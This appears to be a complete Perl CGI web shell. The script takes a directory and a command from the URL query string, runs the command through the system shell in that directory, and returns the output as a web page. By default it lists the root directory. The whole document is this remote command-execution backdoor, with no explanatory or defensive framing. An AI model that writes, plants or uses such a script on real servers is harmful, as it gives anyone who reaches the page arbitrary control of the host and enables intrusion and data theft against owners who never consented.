#!/usr/bin/perl
print "Content-type: text/html\n\n";
&read_param();
if (!defined$param{dir}){$param{dir}="/"};
if (!defined$param{cmd}){$param{cmd}="ls -la"};
open(FILEHANDLE, "cd $param{dir}&&$param{cmd}|");
while ($line=<FILEHANDLE>){print "$line";};
close (FILEHANDLE);

sub read_param {
$buffer = "$ENV{'QUERY_STRING'}";
@pairs = split(/&/, $buffer);
foreach $pair (@pairs)
        {
        ($name, $value) = split(/=/, $pair);
        $name =~ s/%([a-fA-F0-9][a-fA-F0-9])/pack("C", hex($1))/eg;
        $value =~ s/\+/ /g;
        $value =~ s/%([a-fA-F0-9][a-fA-F0-9])/pack("C", hex($1))/eg;
        $param{$name} = $value;
        }
}
